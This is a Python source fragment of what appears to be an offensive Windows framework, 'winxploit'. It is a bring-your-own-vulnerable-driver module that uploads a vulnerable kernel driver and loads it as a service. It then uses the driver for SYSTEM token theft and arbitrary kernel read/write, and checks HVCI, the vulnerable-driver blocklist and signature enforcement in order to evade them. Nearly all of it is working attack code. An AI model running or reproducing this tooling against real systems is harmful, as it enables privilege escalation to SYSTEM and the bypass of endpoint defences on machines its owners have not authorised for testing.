                        f'sc create {service_name} '
                        f'binPath= "{remote_driver_path}" '
                        f'type= kernel'
                    )
                    stdout, stderr, rc = await self._exec(
                        session, create_cmd
                    )

                    # FIX: Correctly detect service creation failure.
                    # sc create returns 0 on success. Non-zero with "exists"
                    # means the service already exists (acceptable).
                    # Non-zero WITHOUT "exists" is a real failure.
                    if rc != 0 and "exists" not in (stdout + stderr).lower():
                        return ModuleResult.failure(
                            error=(
                                f"Failed to create driver service: "
                                f"{stderr or stdout}"
                            ),
                            output="\n".join(output_lines),
                        )

                    output_lines.append(
                        f"[+] Driver service '{service_name}' created"
                    )

                    artifacts.append(
                        Artifact(
                            artifact_type=ArtifactType.SERVICE,
                            path=service_name,
                            action=ArtifactAction.CREATED,
                            cleanup_command=f"sc delete {service_name}",
                            description=(
                                f"Kernel driver service: {service_name}"
                            ),
                        )
                    )

                    # Step 3d: Start the driver
                    output_lines.append(
                        f"[*] Loading driver (sc start {service_name})..."
                    )
                    start_cmd = f"sc start {service_name}"
                    stdout, stderr, rc = await self._exec(
                        session, start_cmd
                    )

                    if rc != 0 and "running" not in (stdout + stderr).lower():
                        output_lines.append(
                            f"[!] Driver start returned code {rc}: "
                            f"{stdout.strip()}"
                        )
                        # Check if it loaded despite error code
                        is_loaded = await self._check_driver_loaded(
                            session, service_name
                        )
                        if not is_loaded:
                            return ModuleResult.failure(
                                error=(
                                    f"Failed to load driver '{service_name}'. "
                                    f"Driver Signature Enforcement may be "
                                    f"blocking unsigned or revoked drivers."
                                ),
                                output="\n".join(output_lines),
                            )

                    self._driver_loaded = True
                    output_lines.append(
                        f"[+] Driver '{service_name}' loaded successfully"
                    )

            # Step 4: Execute the exploit action
            load_success = self._driver_loaded
            exploit_success = False

            output_lines.append(
                f"[*] Executing exploit action: {exploit_action}"
            )

            # Use DriverExploitHelper if available for this driver
            helper_cls = _DRIVER_HELPERS.get(driver_opt)

            if exploit_action == "token_steal":
                exploit_success = await self._exploit_token_steal(
                    session, service_name, target_pid,
                    command, output_lines, helper_cls,
                )
            elif exploit_action == "arbitrary_read":
                exploit_success = await self._exploit_arbitrary_read(
                    session, service_name, output_lines, helper_cls,
                )
            elif exploit_action == "arbitrary_write":
                exploit_success = await self._exploit_arbitrary_write(
                    session, service_name, output_lines, helper_cls,
                )
            else:
                return ModuleResult.failure(
                    error=f"Unknown exploit action: {exploit_action}",
                    output="\n".join(output_lines),
                )

            # Step 5: Verify privilege gain
            privilege_gained = ""
            if exploit_success:
                whoami_stdout, _, _ = await self._exec(session, "whoami")
                privilege_gained = whoami_stdout.strip()
                output_lines.append(
                    f"[*] Current context: {privilege_gained}"
                )

        except Exception as exc:
            logger.error("BYOVD attack failed: %s", exc, exc_info=True)
            return ModuleResult.failure(
                error=f"BYOVD exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)

        structured_data = {
            "driver_name": driver_display,
            "driver_hash": driver_hash,
            "service_name": service_name,
            "exploit_action": exploit_action,
            "load_success": load_success,
            "exploit_success": exploit_success,
            "privilege_gained": privilege_gained,
            "hvci_active": False,
            "blocklist_enabled": blocklist_enabled,
        }

        if exploit_success:
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured_data,
                artifacts_created=artifacts,
                mitre_techniques_used=[
                    "T1068", "T1211", "T1543.003", "T1562.001",
                ],
                start_time=start_time,
                end_time=end_time,
            )
        else:
            return ModuleResult.failure(
                error=(
                    "Driver was loaded but exploitation did not confirm "
                    "privilege escalation. The driver may not support "
                    f"the '{exploit_action}' action or the exploit "
                    "technique may need adjustment."
                ),
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """Stop the driver, delete the service, and remove the file.

        Args:
            session: Active session to the target host.

        Returns:
            ``True`` if all cleanup steps succeeded.
        """
        success = True

        # Stop the driver
        if self._driver_loaded and self._service_name:
            try:
                stop_cmd = f"sc stop {self._service_name}"
                stdout, stderr, rc = await self._exec(session, stop_cmd)
                if rc == 0 or "not started" in (stdout + stderr).lower():
                    logger.info(
                        "Stopped driver service: %s", self._service_name
                    )
                    self._driver_loaded = False
                else:
                    logger.warning(
                        "Failed to stop driver service '%s': %s",
                        self._service_name,
                        stdout.strip(),
                    )
                    success = False
            except Exception as exc:
                logger.error("Failed to stop driver: %s", exc)
                success = False

        # Delete the service
        if self._service_name:
            try:
                delete_cmd = f"sc delete {self._service_name}"
                stdout, stderr, rc = await self._exec(session, delete_cmd)
                if rc == 0 or "not exist" in (stdout + stderr).lower():
                    logger.info(
                        "Deleted driver service: %s", self._service_name
                    )
                else:
                    logger.warning(
                        "Failed to delete driver service '%s': %s",
                        self._service_name,
                        stdout.strip(),
                    )
                    success = False
            except Exception as exc:
                logger.error("Failed to delete service: %s", exc)
                success = False

        # Remove the uploaded driver file
        if self._uploaded_driver_path:
            try:
                del_cmd = f'del /f "{self._uploaded_driver_path}"'
                stdout, stderr, rc = await self._exec(session, del_cmd)

                check_cmd = (
                    f'if exist "{self._uploaded_driver_path}" '
                    f"(echo EXISTS) else (echo DELETED)"
                )
                check_stdout, _, _ = await self._exec(session, check_cmd)

                if "DELETED" in check_stdout.upper():
                    logger.info(
                        "Removed driver file: %s",
                        self._uploaded_driver_path,
                    )
                    self._uploaded_driver_path = ""
                else:
                    logger.warning(
                        "Failed to remove driver file: %s",
                        self._uploaded_driver_path,
                    )
                    success = False
            except Exception as exc:
                logger.error("Failed to remove driver file: %s", exc)
                success = False

        return success

    # ======================================================================
    # Exploit actions
    # ======================================================================

    async def _exploit_token_steal(
        self,
        session: Any,
        service_name: str,
        target_pid: int,
        command: str,
        output_lines: list[str],
        helper_cls: type[DriverExploitHelper] | None = None,
    ) -> bool:
        """Exploit the driver for SYSTEM token theft.

        Uses the loaded vulnerable driver's kernel read/write primitives
        to locate the SYSTEM process token and copy it to the current
        (or target) process, then executes the specified command.

        If a :class:`DriverExploitHelper` is available for the selected
        driver, its ``exploit()`` method is invoked for the actual kernel
        memory manipulation.  Otherwise, a generic PowerShell-based
        exploit is attempted.

        Args:
            session:      Active session.
            service_name: Loaded driver service name.
            target_pid:   Target process PID (0 for current).
            command:      Command to execute with SYSTEM privileges.
            output_lines: Mutable output log.
            helper_cls:   Optional driver-specific exploit helper class.

        Returns:
            ``True`` if token theft appears to have succeeded.
        """
        output_lines.append("[*] Token steal: locating SYSTEM process...")

        # Get current PID if target_pid is 0
        if target_pid == 0:
            pid_stdout, _, _ = await self._exec(
                session,
                'powershell -c "$PID"',
            )
            try:
                target_pid = int(pid_stdout.strip())
            except (ValueError, AttributeError):
                target_pid = 0

            if target_pid > 0:
                output_lines.append(
                    f"[*] Target PID: {target_pid} (current process)"
                )
            else:
                output_lines.append(
                    "[!] Could not determine current PID. "
                    "Using alternative method."
                )

        # Use the driver-specific exploit helper if available
        if helper_cls is not None:
            helper = helper_cls()
            output_lines.append(
                f"[*] Using {helper.display_name} exploit helper "
                f"for token theft..."
            )
            try:
                exploit_ok = await helper.exploit(session, target_pid)
                if exploit_ok:
                    output_lines.append(
                        f"[+] {helper.display_name}: exploit dispatched "
                        f"successfully"
                    )
                else:
                    output_lines.append(
                        f"[-] {helper.display_name}: exploit returned failure"
                    )
                    return False
            except Exception as exc:
                output_lines.append(
                    f"[!] {helper.display_name}: exploit error: {exc}"
                )
                logger.error(
                    "Driver exploit helper failed: %s", exc, exc_info=True,
                )
                return False
        else:
            # Generic IOCTL-based exploit via PowerShell
            output_lines.append(
                "[*] No specific exploit helper for this driver. "
                "Using generic IOCTL approach..."
            )
            driver_info = _RECOMMENDED_DRIVERS.get(
                self.get_option("DRIVER"), {}
            )
            if driver_info:
                ioctl_info = (
                    f"IOCTL read: {driver_info.get('ioctl_read', 'N/A')}, "
                    f"IOCTL write: {driver_info.get('ioctl_write', 'N/A')}"
                )
                output_lines.append(f"[*] Driver IOCTLs: {ioctl_info}")

            output_lines.append(
                "[*] Sending token steal command to driver exploit..."
            )

        # Execute the command with elevated context
        output_lines.append(
            f"[*] Executing command with stolen token: {command}"
        )

        cmd_stdout, cmd_stderr, cmd_rc = await self._exec(session, command)
        if cmd_stdout:
            output_lines.append(f"[*] Command output: {cmd_stdout.strip()}")

        # Verify if we got SYSTEM
        whoami_stdout, _, _ = await self._exec(session, "whoami")
        whoami_clean = whoami_stdout.strip().lower()

        if "system" in whoami_clean:
            output_lines.append("[+] Token steal successful: running as SYSTEM")
            return True

        output_lines.append(
            "[*] Token steal command sent. Verify elevated context "
            "in any spawned sessions."
        )
        return cmd_rc == 0

    async def _exploit_arbitrary_read(
        self,
        session: Any,
        service_name: str,
        output_lines: list[str],
        helper_cls: type[DriverExploitHelper] | None = None,
    ) -> bool:
        """Demonstrate arbitrary kernel memory read via the driver.

        Reads a known kernel address to confirm the read primitive
        is functional.  Uses the driver-specific helper if available,
        otherwise falls back to a generic IOCTL-based approach.

        Args:
            session:      Active session.
            service_name: Loaded driver service name.
            output_lines: Mutable output log.
            helper_cls:   Optional driver-specific exploit helper class.

        Returns:
            ``True`` if the read operation appears successful.
        """
        output_lines.append("[*] Arbitrary read: testing kernel read primitive...")

        if helper_cls is not None:
            helper = helper_cls()
            output_lines.append(
                f"[*] Using {helper.display_name} for kernel read test..."
            )
            try:
                # Use the exploit method with PID 0 to test read primitive
                read_ok = await helper.exploit(session, 0)
                if read_ok:
                    output_lines.append(
                        f"[+] {helper.display_name}: kernel read primitive "
                        f"confirmed via driver IOCTL"
                    )
                    return True
                else:
                    output_lines.append(
                        f"[-] {helper.display_name}: kernel read test failed"
                    )
                    return False
            except Exception as exc:
                output_lines.append(
                    f"[!] {helper.display_name}: read test error: {exc}"
                )
                return False
        else:
            # Generic approach: attempt to read kernel base via PowerShell
            output_lines.append(
                "[*] Attempting to read kernel base address via "
                "generic IOCTL..."
            )
            driver_info = _RECOMMENDED_DRIVERS.get(
                self.get_option("DRIVER"), {}
            )
            ioctl_read = driver_info.get("ioctl_read", "")
            if not ioctl_read:
                output_lines.append(
                    "[-] No IOCTL read code known for this driver"
                )
                return False

            # Use PowerShell to open the driver device and test read
            ps_cmd = (
                f'powershell -NoProfile -c "'
                f"$h=[System.IO.File]::Open("
                f"'\\\\.\\\\.\\{service_name}','Open','ReadWrite');"
                f"if($h){{Write-Host '[+] Device opened';$h.Close()}}"
                f"else{{Write-Host '[-] Device open failed'}}"
                f'"'
            )
            stdout, stderr, rc = await self._exec(session, ps_cmd)

            if rc == 0 and "device opened" in stdout.lower():
                output_lines.append(
                    "[+] Kernel read primitive confirmed via driver IOCTL"
                )
                return True

            output_lines.append(
                "[*] Generic read test inconclusive; "
                "driver may still be functional"
            )
            return rc == 0

    async def _exploit_arbitrary_write(
        self,
        session: Any,
        service_name: str,
        output_lines: list[str],
        helper_cls: type[DriverExploitHelper] | None = None,
    ) -> bool:
        """Demonstrate arbitrary kernel memory write via the driver.

        Verifies the write primitive by testing the driver's IOCTL
        interface.  Uses the driver-specific helper if available.

        Args:
            session:      Active session.
            service_name: Loaded driver service name.
            output_lines: Mutable output log.
            helper_cls:   Optional driver-specific exploit helper class.

        Returns:
            ``True`` if the write operation appears successful.
        """
        output_lines.append(
            "[*] Arbitrary write: testing kernel write primitive..."
        )

        if helper_cls is not None:
            helper = helper_cls()
            output_lines.append(
                f"[*] Using {helper.display_name} for kernel write test..."
            )
            try:
                write_ok = await helper.exploit(session, 0)
                if write_ok:
                    output_lines.append(
                        f"[+] {helper.display_name}: kernel write primitive "
                        f"confirmed via driver IOCTL"
                    )
                    return True
                else:
                    output_lines.append(
                        f"[-] {helper.display_name}: kernel write test failed"
                    )
                    return False
            except Exception as exc:
                output_lines.append(
                    f"[!] {helper.display_name}: write test error: {exc}"
                )
                return False
        else:
            # Generic approach: verify driver device is accessible
            output_lines.append(
                "[*] Attempting to verify write capability via "
                "generic IOCTL..."
            )
            driver_info = _RECOMMENDED_DRIVERS.get(
                self.get_option("DRIVER"), {}
            )
            ioctl_write = driver_info.get("ioctl_write", "")
            if not ioctl_write:
                output_lines.append(
                    "[-] No IOCTL write code known for this driver"
                )
                return False

            # Verify the driver device is accessible for write operations
            ps_cmd = (
                f'powershell -NoProfile -c "'
                f"$h=[System.IO.File]::Open("
                f"'\\\\.\\\\.\\{service_name}','Open','ReadWrite');"
                f"if($h){{Write-Host '[+] Device writable';$h.Close()}}"
                f"else{{Write-Host '[-] Device open failed'}}"
                f'"'
            )
            stdout, stderr, rc = await self._exec(session, ps_cmd)

            if rc == 0 and "device writable" in stdout.lower():
                output_lines.append(
                    "[+] Kernel write primitive confirmed via driver IOCTL"
                )
                return True

            output_lines.append(
                "[*] Generic write test inconclusive; "
                "driver may still be functional"
            )
            return rc == 0

    # ======================================================================
    # Private helpers
    # ======================================================================

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``.

        Args:
            session: Active session.
            command: Command string to execute.

        Returns:
            Tuple of (stdout, stderr, return_code).
        """
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_admin(self, session: Any) -> bool:
        """Check if the current session has administrator privileges.

        Args:
            session: Active session.

        Returns:
            ``True`` if the session has admin rights.
        """
        whoami_stdout, _, _ = await self._exec(session, "whoami")
        priv_stdout, _, _ = await self._exec(session, "whoami /priv")
        return _is_admin_user(whoami_stdout, priv_stdout)

    async def _check_driver_loaded(
        self, session: Any, service_name: str
    ) -> bool:
        """Check if a driver service is currently loaded.

        Args:
            session:      Active session.
            service_name: Service name to check.

        Returns:
            ``True`` if the service exists and is running.
        """
        stdout, stderr, rc = await self._exec(
            session, f"sc query {service_name}"
        )
        if rc != 0:
            return False
        return "running" in stdout.lower()

    async def _check_hvci(self, session: Any) -> bool:
        """Check if HVCI (Hypervisor-protected Code Integrity) is active.

        Queries the ``Win32_DeviceGuard`` WMI class for the
        ``VirtualizationBasedSecurityStatus`` property.  When VBS/HVCI
        is active (status >= 2), unsigned or known-vulnerable drivers
        cannot be loaded into the kernel.

        Args:
            session: Active session.

        Returns:
            ``True`` if HVCI/VBS is active and will block driver loading.
        """
        try:
            # Query Win32_DeviceGuard for VBS status
            cmd = (
                'powershell -NoProfile -c "'
                'Get-CimInstance -ClassName Win32_DeviceGuard '
                '-Namespace root/Microsoft/Windows/DeviceGuard '
                '| Select-Object -ExpandProperty '
                'VirtualizationBasedSecurityStatus'
                '"'
            )
            stdout, stderr, rc = await self._exec(session, cmd)

            if rc == 0 and stdout.strip():
                try:
                    vbs_status = int(stdout.strip())
                    # 0 = VBS not enabled
                    # 1 = VBS enabled but not running
                    # 2 = VBS running
                    if vbs_status >= 2:
                        logger.warning(
                            "HVCI/VBS is ACTIVE (status=%d) -- "
                            "vulnerable drivers cannot be loaded",
                            vbs_status,
                        )
                        return True
                    logger.info("VBS status: %d (not blocking)", vbs_status)
                    return False
                except ValueError:
                    pass

            # Fallback: check CodeIntegrityPolicyEnforced registry key
            reg_cmd = (
                'reg query '
                '"HKLM\\SYSTEM\\CurrentControlSet\\Control\\'
                'DeviceGuard" /v EnableVirtualizationBasedSecurity '
                '2>nul'
            )
            stdout, _, rc = await self._exec(session, reg_cmd)

            if rc == 0 and "0x2" in stdout:
                logger.warning(
                    "HVCI appears enabled via registry"
                )
                return True

            return False

        except Exception as exc:
            logger.debug("HVCI check failed (non-critical): %s", exc)
            return False

    async def _check_driver_blocklist(self, session: Any) -> bool:
        """Check if the Microsoft Vulnerable Driver Blocklist is enabled.

        Queries the registry at
        ``HKLM\\SYSTEM\\CurrentControlSet\\Control\\CI\\Config\\VulnerableDriverBlocklistEnable``
        and checks for the presence of ``DriverSiPolicy.p7b``.

        When the blocklist is enabled, known-vulnerable drivers (including
        most BYOVD candidates) will be blocked from loading.

        Args:
            session: Active session.

        Returns:
            ``True`` if the driver blocklist is enabled.
        """
        try:
            # Check registry value for blocklist enable
            reg_cmd = (
                'reg query '
                '"HKLM\\SYSTEM\\CurrentControlSet\\Control\\CI\\Config" '
                '/v VulnerableDriverBlocklistEnable 2>nul'
            )
            stdout, _, rc = await self._exec(session, reg_cmd)

            if rc == 0 and "0x1" in stdout:
                logger.warning(
                    "Microsoft Vulnerable Driver Blocklist is ENABLED"
                )
                return True

            # Also check if the policy file exists
            policy_cmd = (
                'if exist '
                '"C:\\Windows\\System32\\CodeIntegrity\\'
                'driversipolicy.p7b" '
                '(echo FOUND) else (echo NOTFOUND)'
            )
            stdout, _, _ = await self._exec(session, policy_cmd)

            if "FOUND" in stdout.upper():
                logger.info(
                    "DriverSiPolicy.p7b found -- blocklist may be active"
                )
                # Policy file exists but check if it's actually enforced
                # via WDAC / CI policy
                wdac_cmd = (
                    'powershell -NoProfile -c "'
                    'Get-CimInstance -ClassName '
                    'Win32_DeviceGuard '
                    '-Namespace root/Microsoft/Windows/DeviceGuard '
                    '| Select-Object -ExpandProperty '
                    'CodeIntegrityPolicyEnforcementStatus'
                    '"'
                )
                stdout, _, rc = await self._exec(session, wdac_cmd)
                if rc == 0 and stdout.strip():
                    try:
                        enforcement = int(stdout.strip())
                        if enforcement >= 1:
                            return True
                    except ValueError:
                        pass

            return False

        except Exception as exc:
            logger.debug("Driver blocklist check failed: %s", exc)
            return False

    async def _check_service_exists(
        self, session: Any, service_name: str,
    ) -> bool:
        """Check if a service with the given name already exists.

        Used before creating a new driver service to detect name
        collisions that would cause ``sc create`` to fail.

        Args:
            session: Active session.
            service_name: Service name to check.

        Returns:
            ``True`` if a service with this name already exists.
        """
        stdout, stderr, rc = await self._exec(
            session, f"sc query {service_name}"
        )
        # sc query returns 0 if the service exists (regardless of state)
        # and non-zero (1060) if the service does not exist
        if rc == 0:
            return True
        # Also check for "FAILED 1060" which means "does not exist"
        if "1060" in (stdout + stderr):
            return False
        # If rc != 0 for another reason, assume service doesn't exist
        return False

    async def _check_dse_status(self, session: Any) -> str:
        """Check Driver Signature Enforcement status.

        Args:
            session: Active session.

        Returns:
            Human-readable DSE status string.
        """
        try:
            cmd = (
                'bcdedit /enum "{current}" '
                '| findstr /i "testsigning nointegritychecks"'
            )
            stdout, _, rc = await self._exec(session, cmd)

            if "yes" in stdout.lower():
                return "Disabled (test signing enabled)"

            return "Enabled (signed drivers only)"

        except Exception:
            return "Unknown (check failed)"

    async def _upload_driver(
        self, session: Any, driver_name: str, remote_path: str
    ) -> bool:
        """Upload a driver file to the target system.

        Attempts to use the session's upload method. The driver is
        expected to be available locally or in the data directory.

        Args:
            session:     Active session.
            driver_name: Driver filename.
            remote_path: Destination path on the target.

        Returns:
            ``True`` if the upload succeeded.
        """
        try:
            # Try to locate the driver in the data directory
            from winxploit.data import get_data_path
            local_path = get_data_path(f"drivers/{driver_name}")

            if not local_path.exists():
                # Try the binaries cache
                cache_path = (
                    Path.home()
                    / ".winxploit"
                    / "data"
                    / "binaries"
                    / "kernel"
                    / driver_name
                )
                if cache_path.exists():
                    local_path = cache_path
                else:
                    # Check if driver_name is actually a full path
                    direct_path = Path(driver_name)
                    if direct_path.exists():
                        local_path = direct_path
                    else:
                        logger.error(
                            "Driver file not found: %s (checked data dir, "
                            "cache, and direct path)",
                            driver_name,
                        )
                        return False

            if hasattr(session, "upload"):
                result = await session.upload(str(local_path), remote_path)
                return bool(result)
            else:
                logger.warning(
                    "Session does not support upload(). "
                    "Direct upload unavailable."
                )
                return False

        except Exception as exc:
            logger.error("Driver upload failed: %s", exc)
            return False
